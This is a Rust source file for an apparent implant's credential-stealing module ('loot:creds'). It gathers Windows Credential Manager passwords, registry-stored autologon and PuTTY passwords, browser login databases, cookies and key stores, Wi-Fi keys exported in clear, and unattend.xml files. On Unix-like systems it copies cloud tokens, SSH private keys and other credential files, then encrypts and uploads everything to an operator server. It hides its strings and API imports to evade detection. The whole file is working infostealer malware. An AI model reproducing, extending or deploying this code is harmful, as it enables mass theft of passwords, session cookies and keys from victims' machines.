// src/agent/loot.rs
//
// Credential collector ("loot:creds"). Gathers credentials from every
// reachable source on the host, writes a report directory, then uploads
// it to the server loot store (downloads/<host>/downloads) through the
// standard recursive-download path. Runs fully in the background so the
// command loop is never stalled.

use serde_json::{json, Value};
use std::fs;
use std::path::{Path, PathBuf};
use strcrypt::aes_str;
use crate::strcrypt_rt;
type WireTx = tokio::sync::mpsc::Sender<Vec<u8>>;

use crate::agent::handlers::HandlerContext;
use crate::agent::pty::send_wire;

/// Shared collector core. Everything the collectors produce lands in the
/// staging WORKSPACE (plaintext only transiently during collection); the
/// caller seals it into the encrypted store before anything rests on disk.
/// Returns None only when staging cannot be created.
fn build_report() -> Option<(crate::agent::staging::Staging, Value)> {
    let staging = crate::agent::staging::Staging::create().ok()?;
    let work = staging.work_dir();
    if fs::create_dir_all(work.join("files")).is_err() {
        return None;
    }

    let mut report = json!({
        "tool": "rcm loot:creds",
        "collected_at": chrono::Utc::now().to_rfc3339(),
        "hostname": hostname(),
        "user": username(),
        "sections": {},
    });

    #[cfg(target_os = "windows")]
    win::collect(&work, &mut report);
    #[cfg(not(target_os = "windows"))]
    unix::collect(&work, &mut report);

    Some((staging, report))
}

/// Seal every file in the workspace into the encrypted store (shredding
/// the plaintext copies) and drop the emptied workspace dir.
fn seal_report(staging: &mut crate::agent::staging::Staging, report: &Value) {
    let work = staging.work_dir();
    if let Ok(j) = serde_json::to_string_pretty(report) {
        let _ = fs::write(work.join("index.json"), j);
    }
    let mut files = Vec::new();
    walk(&work, &mut files);
    files.sort();
    for path in &files {
        let fwd = path.to_string_lossy().replace('\\', "/");
        let rel = match fwd.strip_prefix(&format!("{}/", work.to_string_lossy().replace('\\', "/"))) {
            Some(r) => r.to_string(),
            None => fwd.clone(),
        };
        if rel.contains('|') || rel.contains('\n') || rel.contains('\r') {
            continue; // would break wire framing
        }
        let _ = staging.seal_file(&rel, path);
    }
    let _ = fs::remove_dir_all(&work);
}

/// Collect credentials and upload the report. Returns a one-line summary
/// for the operator. `req_id` tags the upload frames. Runs entirely on a
/// plain std thread: every send below uses blocking_send, which is only
/// legal outside the tokio runtime.
pub fn collect_blocking(ctx: &HandlerContext, req_id: u64) -> String {
    let Some((mut staging, report)) = build_report() else {
        return "loot:creds: cannot create staging".to_string();
    };

    seal_report(&mut staging, &report);
    let (files, bytes) = upload_staging_blocking(&ctx.tx, req_id, &staging, UploadDest::Downloads);
    staging.wipe();
    format!("loot:creds: report uploaded to loot ({files} files, {bytes} bytes)")
}

/// Stealer collection: same collector core, but the sealed artifacts are
/// routed into the package OUTPUT tree (output/stealer/files) rather than
/// downloads/, and the report is ALSO flattened into the STEALER_DUMP
/// JSONL stream (one line per credential artifact / exfiltrated file).
/// The returned string is the marker-anchored dump the server ingests
/// into output/stealer/logs as the metadata document. Runs on a plain
/// std thread - every send below uses blocking_send only.
pub fn collect_stealer_blocking(tx: &WireTx, req_id: u64) -> String {
    let Some((mut staging, report)) = build_report() else {
        return String::new();
    };

    seal_report(&mut staging, &report);
    let (files, bytes) =
        upload_staging_blocking(tx, req_id, &staging, UploadDest::Output("output/stealer/files"));
    staging.wipe();

    let jsonl = report_to_stealer_jsonl(&report);
    let mut dump = format!("{}\n", aes_str!("STEALER_DUMP:"));
    dump.push_str(&jsonl);
    tracing::debug!(
        "stealer: {} files, {} bytes uploaded; {} jsonl entries",
        files,
        bytes,
        jsonl.lines().count()
    );
    dump
}

/// Flatten a collector report into the STEALER_DUMP JSONL contract the
/// server ingests: {"type":"cred",...} lines for credential material and
/// {"type":"file",...} lines for exfiltrated artifacts. Field order in the
/// objects is irrelevant; the server takes user/target/host plus every
/// other key verbatim into the stealer log fields.
pub fn report_to_stealer_jsonl(report: &Value) -> String {
    let ts = report["collected_at"].as_str()
        .map(str::to_string)
        .unwrap_or_else(|| chrono::Utc::now().to_rfc3339());
    let host = report["hostname"].as_str().unwrap_or("").to_string();
    let mut out = String::new();
    let mut line = |v: Value| {
        out.push_str(&v.to_string());
        out.push('\n');
    };
    let sections = &report["sections"];

    // Credential Manager: [{target,user,type,password}]
    for e in sections["credential_manager"].as_array().into_iter().flatten() {
        if e.get("error").is_some() {
            continue;
        }
        line(json!({
            "type": "cred",
            "timestamp": ts.clone(),
            "source": "credential_manager",
            "host": host.clone(),
            "user": e["user"].as_str().unwrap_or(""),
            "target": e["target"].as_str().unwrap_or(""),
            "type_id": e["type"].clone(),
            "password": e["password"].as_str().unwrap_or(""),
        }));
    }

    // Winlogon autologon: flat map of registry values.
    if let Some(wl) = sections["winlogon_autologon"].as_object() {
        let user = wl.get("DefaultUserName").and_then(|v| v.as_str()).unwrap_or("");
        let mut fields = serde_json::Map::new();
        for (k, v) in wl {
            fields.insert(k.clone(), v.clone());
        }
        line(json!({
            "type": "cred",
            "timestamp": ts.clone(),
            "source": "winlogon_autologon",
            "host": host.clone(),
            "user": user,
            "fields": Value::Object(fields),
        }));
    }

    // PuTTY sessions: [{session,HostName,...,ProxyPassword,...}]
    for e in sections["putty_sessions"].as_array().into_iter().flatten() {
        let mut fields = serde_json::Map::new();
        for (k, v) in e.as_object().into_iter().flatten() {
            if k != "session" {
                fields.insert(k.clone(), v.clone());
            }
        }
        line(json!({
            "type": "cred",
            "timestamp": ts.clone(),
            "source": "putty_sessions",
            "host": host.clone(),
            "user": e["UserName"].as_str().unwrap_or(""),
            "target": e["HostName"].as_str().unwrap_or(""),
            "fields": Value::Object(fields),
        }));
    }

    // WiFi profiles: [{profile,exported,note?,error?}]
    for e in sections["wifi"].as_array().into_iter().flatten() {
        line(json!({
            "type": "cred",
            "timestamp": ts.clone(),
            "source": "wifi",
            "host": host.clone(),
            "target": e["profile"].as_str().unwrap_or(""),
            "exported": e["exported"].clone(),
            "note": e["note"].as_str().unwrap_or(""),
        }));
    }

    // Exfiltrated file artifacts: browser vaults, unattended-install
    // inlines (content kept - they ARE the credential material), and the
    // POSIX dotfiles/ssh/firefox snapshot. Entry "source" keys hold the
    // original on-disk path, so they are renamed to "path" here.
    for (section, source) in [
        ("browser_vault_files", "browser_vault_files"),
        ("unattended_install_files", "unattended_install_files"),
        ("credential_files", "credential_files"),
    ] {
        for e in sections[section].as_array().into_iter().flatten() {
            let mut obj = serde_json::Map::new();
            obj.insert("type".into(), "file".into());
            obj.insert("timestamp".into(), ts.clone().into());
            obj.insert("source".into(), source.into());
            obj.insert("host".into(), host.clone().into());
            if let Some(eobj) = e.as_object() {
                for (k, val) in eobj {
                    let key = if k == "source" { "path" } else { k.as_str() };
                    obj.insert(key.to_string(), val.clone());
                }
            }
            line(Value::Object(obj));
        }
    }

    out
}

// ── Encrypted-staging wire uploader ─────────────────────────────────────
//
// Uploads decrypt straight out of the staging store in memory onto the
// TLS wire; no plaintext artifact ever exists on disk at upload time.
// Two destinations:
// UploadDest::Downloads - legacy loot store, exact file:meta /
// file:chunk / file:report_batch framing the server already ingests.
// UploadDest::Output(root) - tool-output tree: out:chunk frames the
// server stores under output/<tool>/... in the RCM package.
// Every send uses blocking_send from a dedicated std thread (always
// legal, unlike the spawn/spawn_blocking machinery in the handlers).

const UPLOAD_CHUNK: usize = 1024 * 1024; // 1 MB raw -> ~1.4 MB wire frame
const UPLOAD_PACE_MS: u64 = 20;

pub enum UploadDest<'a> {
    Downloads,
    Output(&'a str),
}

fn walk(dir: &Path, out: &mut Vec<PathBuf>) {
    if let Ok(rd) = fs::read_dir(dir) {
        for e in rd.flatten() {
            let p = e.path();
            if p.is_dir() {
                walk(&p, out);
            } else if p.is_file() {
                out.push(p);
            }
        }
    }
}

fn wire(tx: &WireTx, req_id: u64, output: String) -> bool {
    send_wire(tx, req_id, output);
    true
}

/// Stream one staged artifact (decrypted in memory) as wire frames.
/// Returns bytes sent.
fn upload_entry(
    tx: &WireTx,
    req_id: u64,
    dest: &UploadDest,
    batch: &str,
    rel: &str,
    data: &[u8],
    meta_b64: Option<&str>,
) -> Option<u64> {
    use base64::Engine as _;
    use sha2::Digest as _;

    if rel.contains('|') || rel.contains('\n') || rel.contains('\r') {
        return None; // would break pipe framing; skip
    }

    let total = if data.is_empty() {
        1
    } else {
        (data.len() as u64 + UPLOAD_CHUNK as u64 - 1) / UPLOAD_CHUNK as u64
    };

    if let UploadDest::Downloads = dest {
        if let Some(meta) = meta_b64 {
            wire(tx, req_id, format!("{}|{batch}|{rel}|{rel}|{meta}", aes_str!("file:meta")));
        }
    }

    let mut whole = sha2::Sha256::new();
    let mut sent: u64 = 0;
    for idx in 0..total {
        let start = idx as usize * UPLOAD_CHUNK;
        let end = ((idx + 1) as usize * UPLOAD_CHUNK).min(data.len());
        let chunk = &data[start..end];
        let chunk_sha = format!("{:x}", sha2::Sha256::digest(chunk));
        whole.update(chunk);
        let b64 = base64::engine::general_purpose::STANDARD.encode(chunk);
        let is_last = idx + 1 >= total;
        let line = match dest {
            UploadDest::Downloads => {
                if is_last {
                    format!(
                        "{}|{batch}|loot|{rel}|{idx}|{total}|{b64}|{chunk_sha}|{:x}",
                        aes_str!("file:chunk"),
                        whole.clone().finalize()
                    )
                } else {
                    format!("{}|{batch}|loot|{rel}|{idx}|{total}|{b64}|{chunk_sha}", aes_str!("file:chunk"))
                }
            }
            UploadDest::Output(root) => {
                if is_last {
                    format!(
                        "{}|{root}|{rel}|{idx}|{total}|{b64}|{chunk_sha}|{:x}",
                        aes_str!("out:chunk"),
                        whole.clone().finalize()
                    )
                } else {
                    format!("{}|{root}|{rel}|{idx}|{total}|{b64}|{chunk_sha}", aes_str!("out:chunk"))
                }
            }
        };
        wire(tx, req_id, line);
        sent += chunk.len() as u64;
        if !is_last {
            std::thread::sleep(std::time::Duration::from_millis(UPLOAD_PACE_MS));
        }
    }
    Some(sent)
}

/// Upload every sealed artifact. Returns (files uploaded, bytes).
pub fn upload_staging_blocking(
    tx: &WireTx,
    req_id: u64,
    staging: &crate::agent::staging::Staging,
    dest: UploadDest,
) -> (usize, u64) {
    let batch = chrono::Utc::now().format("%Y%d%m_%H%M%S_%3f").to_string();
    let mut count = 0usize;
    let mut bytes = 0u64;
    let total_entries = staging.entries().len();
    for (rel, _, meta) in staging.entries() {
        let Ok(data) = staging.open(rel) else { continue };
        if let Some(n) = upload_entry(tx, req_id, &dest, &batch, rel, &data, meta.as_deref()) {
            count += 1;
            bytes += n;
        }
        std::thread::sleep(std::time::Duration::from_millis(1));
    }
    if let UploadDest::Downloads = dest {
        let summary = serde_json::json!({
            "root_path": "staging",
            "total_files_found": total_entries,
            "total_success": count,
            "failed_downloads": total_entries - count,
        });
        wire(tx, req_id, format!("{}|{batch}|loot|{summary}", aes_str!("file:report_batch")));
    }
    (count, bytes)
}

fn hostname() -> String {
    std::env::var("COMPUTERNAME")
        .or_else(|_| std::env::var("HOSTNAME"))
        .unwrap_or_else(|_| "unknown".into())
}

fn username() -> String {
    std::env::var("USERNAME")
        .or_else(|_| std::env::var("USER"))
        .unwrap_or_else(|_| "unknown".into())
}

/// Copy `path` into the report's files/ dir under a sanitized label.
/// Records the outcome in the given JSON array.
fn copy_loot_file(files_dir: &Path, entries: &mut Vec<Value>, label: &str, path: &Path) {
    if !path.is_file() {
        return;
    }
    let meta = match fs::metadata(path) {
        Ok(m) => m,
        Err(_) => return,
    };
    let safe: String = label
        .chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() || c == '-' || c == '_' || c == '.' {
                c
            } else {
                '_'
            }
        })
        .collect();
    let dest = files_dir.join(&safe);
    match fs::copy(path, &dest) {
        Ok(n) => entries.push(json!({
            "source": path.display().to_string(),
            "saved_as": format!("files/{safe}"),
            "size": n,
        })),
        Err(e) => entries.push(json!({
            "source": path.display().to_string(),
            "error": e.to_string(),
            "size": meta.len(),
        })),
    }
}

/// Inline a small text file's content straight into the report.
fn inline_text(entries: &mut Vec<Value>, path: &Path, max_bytes: u64) {
    if !path.is_file() {
        return;
    }
    let meta = match fs::metadata(path) {
        Ok(m) => m,
        Err(_) => return,
    };
    if meta.len() > max_bytes {
        entries.push(json!({
            "path": path.display().to_string(),
            "note": "exists but too large to inline",
            "size": meta.len(),
        }));
        return;
    }
    match fs::read_to_string(path) {
        Ok(content) => entries.push(json!({
            "path": path.display().to_string(),
            "content": content,
            "size": meta.len(),
        })),
        Err(e) => entries.push(json!({
            "path": path.display().to_string(),
            "error": e.to_string(),
            "size": meta.len(),
        })),
    }
}

// ── POSIX collectors ────────────────────────────────────────────────────

#[cfg(not(target_os = "windows"))]
mod unix {
    use super::*;
    use std::env;

    pub fn collect(base: &Path, report: &mut Value) {
        let files_dir = base.join("files");
        let home = env::var("HOME").map(PathBuf::from).unwrap_or_default();

        let mut entries: Vec<Value> = Vec::new();
        let dotfiles = [
            ".aws/credentials",
            ".git-credentials",
            ".npmrc",
            ".netrc",
            ".docker/config.json",
            ".kube/config",
            ".vault-token",
        ];
        for rel in dotfiles {
            copy_loot_file(
                &files_dir,
                &mut entries,
                rel.replace('/', "_").as_str(),
                &home.join(rel),
            );
        }
        if let Ok(rd) = fs::read_dir(home.join(".ssh")) {
            for e in rd.flatten() {
                let p = e.path();
                let name = e.file_name().to_string_lossy().to_string();
                if name.starts_with("id_") || name == "config" || name == "authorized_keys" {
                    copy_loot_file(&files_dir, &mut entries, &format!("ssh_{name}"), &p);
                }
            }
        }
        // Firefox logins + key db.
        let ff = home.join(".mozilla/firefox");
        if let Ok(rd) = fs::read_dir(&ff) {
            for e in rd.flatten() {
                let prof = e.path();
                if !prof.is_dir() {
                    continue;
                }
                let tag = e.file_name().to_string_lossy().replace('.', "_");
                for f in ["logins.json", "key4.db", "cert9.db"] {
                    copy_loot_file(
                        &files_dir,
                        &mut entries,
                        &format!("firefox_{tag}_{f}"),
                        &prof.join(f),
                    );
                }
            }
        }
        report["sections"]["credential_files"] = json!(entries);
    }
}

// ── Windows collectors ──────────────────────────────────────────────────

#[cfg(target_os = "windows")]
mod win {
    use super::*;
    use crate::agent::injection::win_resolve::{fnv1a_32, resolve_ptr};
    use std::env;
    use std::ffi::c_void;

    type Bool = i32;
    type Dword = u32;
    type Lstatus = i32;

    const HKEY_CURRENT_USER: usize = 0x8000_0001;
    const HKEY_LOCAL_MACHINE: usize = 0x8000_0002;
    const KEY_READ: Dword = 0x0002_0019;
    const REG_SZ: Dword = 1;
    const REG_EXPAND_SZ: Dword = 2;

    // advapi32 entry points, resolved lazily (import-table hygiene).
    macro_rules! lazy_api {
        ($fn_name:ident, $export:literal, $ty:ty) => {
            unsafe fn $fn_name() -> Option<$ty> {
                static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
                let p = *P.get_or_init(|| resolve_ptr(b"advapi32.dll\0", fnv1a_32($export)));
                if p == 0 {
                    None
                } else {
                    Some(std::mem::transmute::<usize, $ty>(p))
                }
            }
        };
    }

    #[repr(C)]
    struct CredW {
        flags: Dword,
        cred_type: Dword,
        target_name: *const u16,
        comment: *const u16,
        last_written: u64,
        blob_size: Dword,
        blob: *const u8,
        persist: Dword,
        attribute_count: Dword,
        attributes: usize,
        target_alias: *const u16,
        user_name: *const u16,
    }

    type FnCredEnumerateW = unsafe extern "system" fn(
        filter: *const u16,
        flags: Dword,
        count: *mut Dword,
        creds: *mut *mut *mut CredW,
    ) -> Bool;
    type FnCredFree = unsafe extern "system" fn(buffer: *mut c_void);
    type FnRegOpenKeyExW = unsafe extern "system" fn(
        hkey: usize,
        subkey: *const u16,
        options: Dword,
        sam: Dword,
        result: *mut usize,
    ) -> Lstatus;
    type FnRegCloseKey = unsafe extern "system" fn(hkey: usize) -> Lstatus;
    type FnRegQueryValueExW = unsafe extern "system" fn(
        hkey: usize,
        name: *const u16,
        reserved: *mut Dword,
        value_type: *mut Dword,
        data: *mut u8,
        size: *mut Dword,
    ) -> Lstatus;
    type FnRegEnumKeyExW = unsafe extern "system" fn(
        hkey: usize,
        index: Dword,
        name: *mut u16,
        name_len: *mut Dword,
        reserved: *mut Dword,
        class: *mut u16,
        class_len: *mut Dword,
        last_write: *mut u64,
    ) -> Lstatus;

    lazy_api!(cred_enumerate_w, b"CredEnumerateW", FnCredEnumerateW);
    lazy_api!(cred_free, b"CredFree", FnCredFree);
    lazy_api!(reg_open_key_ex_w, b"RegOpenKeyExW", FnRegOpenKeyExW);
    lazy_api!(reg_close_key, b"RegCloseKey", FnRegCloseKey);
    lazy_api!(
        reg_query_value_ex_w,
        b"RegQueryValueExW",
        FnRegQueryValueExW
    );
    lazy_api!(reg_enum_key_ex_w, b"RegEnumKeyExW", FnRegEnumKeyExW);

    unsafe fn wide_to_string(p: *const u16) -> String {
        if p.is_null() {
            return String::new();
        }
        let mut len = 0usize;
        while *p.add(len) != 0 {
            len += 1;
        }
        String::from_utf16_lossy(std::slice::from_raw_parts(p, len))
    }

    unsafe fn reg_read_string(root: usize, subkey: &str, value: &str) -> Option<String> {
        let f_open = reg_open_key_ex_w()?;
        let f_query = reg_query_value_ex_w()?;
        let f_close = reg_close_key()?;
        let sub_wide: Vec<u16> = subkey.encode_utf16().chain(std::iter::once(0)).collect();
        let val_wide: Vec<u16> = value.encode_utf16().chain(std::iter::once(0)).collect();
        let mut hkey: usize = 0;
        if f_open(root, sub_wide.as_ptr(), 0, KEY_READ, &mut hkey) != 0 {
            return None;
        }
        let mut vtype: Dword = 0;
        let mut size: Dword = 0;
        let r = f_query(
            hkey,
            val_wide.as_ptr(),
            std::ptr::null_mut(),
            &mut vtype,
            std::ptr::null_mut(),
            &mut size,
        );
        if r != 0 || size == 0 || (vtype != REG_SZ && vtype != REG_EXPAND_SZ) {
            f_close(hkey);
            return None;
        }
        let mut buf = vec![0u8; size as usize + 2];
        let r = f_query(
            hkey,
            val_wide.as_ptr(),
            std::ptr::null_mut(),
            &mut vtype,
            buf.as_mut_ptr(),
            &mut size,
        );
        f_close(hkey);
        if r != 0 {
            return None;
        }
        let units = (size as usize) / 2;
        let slice = std::slice::from_raw_parts(buf.as_ptr() as *const u16, units);
        Some(
            String::from_utf16_lossy(slice)
                .trim_end_matches('\0')
                .to_string(),
        )
    }

    unsafe fn reg_enum_subkeys(root: usize, subkey: &str) -> Vec<String> {
        let mut out = Vec::new();
        let (Some(f_open), Some(f_enum), Some(f_close)) =
            (reg_open_key_ex_w(), reg_enum_key_ex_w(), reg_close_key())
        else {
            return out;
        };
        let sub_wide: Vec<u16> = subkey.encode_utf16().chain(std::iter::once(0)).collect();
        let mut hkey: usize = 0;
        if f_open(root, sub_wide.as_ptr(), 0, KEY_READ, &mut hkey) != 0 {
            return out;
        }
        let mut name = [0u16; 512];
        let mut idx = 0;
        loop {
            let mut name_len = name.len() as Dword;
            let r = f_enum(
                hkey,
                idx,
                name.as_mut_ptr(),
                &mut name_len,
                std::ptr::null_mut(),
                std::ptr::null_mut(),
                std::ptr::null_mut(),
                std::ptr::null_mut(),
            );
            if r != 0 {
                break;
            }
            out.push(String::from_utf16_lossy(&name[..name_len as usize]));
            idx += 1;
        }
        f_close(hkey);
        out
    }

    /// Credential Manager: enumerate generic credentials. Generic and
    /// domain-visible blobs carry the plaintext password (UTF-16LE).
    unsafe fn collect_credman(report: &mut Value) {
        let mut entries: Vec<Value> = Vec::new();
        let Some(f_enum) = cred_enumerate_w() else {
            report["sections"]["credential_manager"] =
                json!([{ "error": "CredEnumerateW unavailable" }]);
            return;
        };
        let mut count: Dword = 0;
        // CredEnumerateW yields CREDENTIALW**: a pointer to an array of
        // pointers. Dereferencing it as a struct array reads pointer bytes
        // as fields, producing garbage blob_size values that blow up on the
        // slice allocation below (ud2 under panic=abort). Deref each entry.
        let mut list: *mut *mut CredW = std::ptr::null_mut();
        if f_enum(std::ptr::null(), 0, &mut count, &mut list) == 0 || list.is_null() {
            report["sections"]["credential_manager"] = json!([]);
            return;
        }
        for i in 0..count as isize {
            let cp = *list.offset(i);
            if cp.is_null() {
                continue;
            }
            let c = &*cp;
            let target = wide_to_string(c.target_name);
            let user = wide_to_string(c.user_name);
            let blob: String = if c.blob.is_null() || c.blob_size == 0 {
                String::new()
            } else if c.blob_size > 64 * 1024 {
                // Real generic-cred blobs are tiny; a huge size means the
                // entry is corrupt or not what we think it is. Do not
                // slice/allocate on a hostile size.
                format!("<{} bytes, not decoded>", c.blob_size)
            } else {
                let bytes = std::slice::from_raw_parts(c.blob, c.blob_size as usize);
                let units: Vec<u16> = bytes
                    .chunks_exact(2)
                    .map(|b| u16::from_le_bytes([b[0], b[1]]))
                    .collect();
                match String::from_utf16(&units) {
                    // Generic / domain-visible-password blobs are plaintext.
                    Ok(s) if c.cred_type == 1 || c.cred_type == 4 => {
                        s.trim_end_matches('\0').to_string()
                    }
                    Ok(s)
                        if s.chars().all(|ch| ch.is_ascii_graphic() || ch == ' ')
                            && !s.is_empty() =>
                    {
                        s.trim_end_matches('\0').to_string()
                    }
                    _ => format!("{} ({} bytes)", "<non-utf16/blob>", c.blob_size),
                }
            };
            entries.push(json!({
                "target": target,
                "user": user,
                "type": c.cred_type,
                "password": blob,
            }));
            if entries.len() >= 1000 {
                break;
            }
        }
        if let Some(f_free) = cred_free() {
            f_free(list as *mut c_void);
        }
        report["sections"]["credential_manager"] = json!(entries);
    }

    /// Registry credential sources: Winlogon autologon + PuTTY sessions.
    unsafe fn collect_registry(report: &mut Value) {
        let mut wl = serde_json::Map::new();
        for v in [
            "AutoAdminLogon",
            "DefaultUserName",
            "DefaultDomainName",
            "DefaultPassword",
            "AltDefaultUserName",
            "AltDefaultPassword",
        ] {
            if let Some(val) = reg_read_string(
                HKEY_LOCAL_MACHINE,
                "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon",
                v,
            ) {
                wl.insert(v.into(), json!(val));
            }
        }
        report["sections"]["winlogon_autologon"] = json!(wl);

        let mut putty: Vec<Value> = Vec::new();
        for session in reg_enum_subkeys(HKEY_CURRENT_USER, "Software\\SimonTatham\\PuTTY\\Sessions")
        {
            let sub = format!("Software\\SimonTatham\\PuTTY\\Sessions\\{session}");
            let mut entry = json!({ "session": session });
            for v in [
                "HostName",
                "PortNumber",
                "UserName",
                "ProxyMethod",
                "ProxyHost",
                "ProxyUsername",
                "ProxyPassword",
                "PublicKeyFile",
            ] {
                if let Some(val) = reg_read_string(HKEY_CURRENT_USER, &sub, v) {
                    entry[v] = json!(val);
                }
            }
            putty.push(entry);
        }
        if !putty.is_empty() {
            report["sections"]["putty_sessions"] = json!(putty);
        }
    }

    /// Snapshot browser credential stores (Chromium-family + Firefox).
    /// The DBs stay locked while a browser runs, so copy (not move) them.
    fn collect_browser_files(base: &Path, report: &mut Value) {
        let files_dir = base.join("files");
        let mut entries: Vec<Value> = Vec::new();
        let local = env::var("LOCALAPPDATA")
            .map(PathBuf::from)
            .unwrap_or_default();
        let roaming = env::var("APPDATA").map(PathBuf::from).unwrap_or_default();

        let vendors: [(&str, PathBuf); 5] = [
            ("Chrome", local.join(aes_str!("Google\\Chrome\\User Data"))),
            ("Edge", local.join(aes_str!("Microsoft\\Edge\\User Data"))),
            (
                "Brave",
                local.join(aes_str!("BraveSoftware\\Brave-Browser\\User Data")),
            ),
            ("Opera", local.join(aes_str!("Opera Software\\Opera Stable"))),
            ("Vivaldi", local.join(aes_str!("Vivaldi\\User Data"))),
        ];
        for (name, root) in vendors {
            if !root.is_dir() {
                continue;
            }
            copy_loot_file(
                &files_dir,
                &mut entries,
                &format!("{name}_LocalState"),
                &root.join("Local State"),
            );
            let mut profiles: Vec<String> = vec!["Default".into()];
            if let Ok(rd) = fs::read_dir(&root) {
                for e in rd.flatten() {
                    let n = e.file_name().to_string_lossy().to_string();
                    if n.starts_with("Profile ") {
                        profiles.push(n);
                    }
                }
            }
            for prof in profiles {
                let pd = root.join(&prof);
                if !pd.is_dir() {
                    continue;
                }
                let tag = prof.replace(' ', "_");
                copy_loot_file(
                    &files_dir,
                    &mut entries,
                    &format!("{name}_{tag}_LoginData"),
                    &pd.join("Login Data"),
                );
                copy_loot_file(
                    &files_dir,
                    &mut entries,
                    &format!("{name}_{tag}_Cookies"),
                    &pd.join("Cookies"),
                );
                copy_loot_file(
                    &files_dir,
                    &mut entries,
                    &format!("{name}_{tag}_Cookies"),
                    &pd.join("Network\\Cookies"),
                );
                for f in ["Login Data For Account", "Web Data"] {
                    copy_loot_file(
                        &files_dir,
                        &mut entries,
                        &format!("{name}_{tag}_{}", f.replace(' ', "_")),
                        &pd.join(f),
                    );
                }
            }
        }

        // Firefox: logins.json + NSS key db per profile.
        let ff_root = roaming.join(aes_str!("Mozilla\\Firefox\\Profiles"));
        if let Ok(rd) = fs::read_dir(&ff_root) {
            for e in rd.flatten() {
                let prof = e.path();
                if !prof.is_dir() {
                    continue;
                }
                let tag = e.file_name().to_string_lossy().replace('.', "_");
                for f in ["logins.json", "key4.db", "cert9.db"] {
                    copy_loot_file(
                        &files_dir,
                        &mut entries,
                        &format!("Firefox_{tag}_{f}"),
                        &prof.join(f),
                    );
                }
            }
        }
        report["sections"]["browser_vault_files"] = json!(entries);
    }

    /// WiFi profiles with keys (netsh export; key=clear needs elevation,
    /// without it the XML still carries profile settings).
    fn collect_wifi(base: &Path, report: &mut Value) {
        let wifi_dir = base.join("wifi");
        let mut entries: Vec<Value> = Vec::new();
        let out = match std::process::Command::new("netsh")
            .args(["wlan", "show", "profiles"])
            .output()
        {
            Ok(o) => o,
            Err(_) => {
                report["sections"]["wifi"] = json!(entries);
                return;
            }
        };
        let text = String::from_utf16_lossy(
            &out.stdout
                .chunks_exact(2)
                .map(|b| u16::from_le_bytes([b[0], b[1]]))
                .collect::<Vec<u16>>(),
        );
        let _ = fs::create_dir_all(&wifi_dir);
        for line in text.lines() {
            let Some((_, name)) = line.split_once(':') else {
                continue;
            };
            let name = name.trim();
            if name.is_empty() {
                continue;
            }
            let r = std::process::Command::new("netsh")
                .args([
                    "wlan",
                    "export",
                    "profile",
                    &format!("name={name}"),
                    &format!("folder={}", wifi_dir.display()),
                    "key=clear",
                ])
                .output();
            match r {
                Ok(o) if o.status.success() =>
                    entries.push(json!({ "profile": name, "exported": true })),
                Ok(o) => entries.push(json!({
                    "profile": name,
                    "exported": false,
                    "note": "export failed (needs elevation for key=clear)",
                    "stderr_tail": String::from_utf8_lossy(&o.stderr).chars().take(120).collect::<String>(),
                })),
                Err(e) => entries.push(json!({ "profile": name, "error": e.to_string() })),
            }
        }
        report["sections"]["wifi"] = json!(entries);
    }

    /// Small unattended-install / scripted-login files, inlined.
    fn collect_unattend(report: &mut Value) {
        let mut entries: Vec<Value> = Vec::new();
        let candidates = [
            PathBuf::from(aes_str!("C:\\\\Windows\\\\Panther\\\\unattend.xml")),
            PathBuf::from(aes_str!("C:\\\\Windows\\\\Panther\\\\unattend\\\\unattend.xml")),
            PathBuf::from(aes_str!("C:\\\\Windows\\\\System32\\\\Sysprep\\\\unattend.xml")),
            PathBuf::from(aes_str!("C:\\\\unattend.xml")),
            PathBuf::from(aes_str!("C:\\\\Windows\\\\setupscripts\\\\unattend.xml")),
        ];
        for p in candidates {
            inline_text(&mut entries, &p, 64 * 1024);
        }
        if !entries.is_empty() {
            report["sections"]["unattended_install_files"] = json!(entries);
        }
    }

    pub fn collect(base: &Path, report: &mut Value) {
        tracing::debug!("loot: collect starting");
        unsafe {
            collect_credman(report);
            tracing::debug!("loot: credential_manager done");
            collect_registry(report);
            tracing::debug!("loot: registry done");
        }
        collect_browser_files(base, report);
        tracing::debug!("loot: browser files done");
        collect_wifi(base, report);
        tracing::debug!("loot: wifi done");
        collect_unattend(report);
        tracing::debug!("loot: unattend done");
    }
}
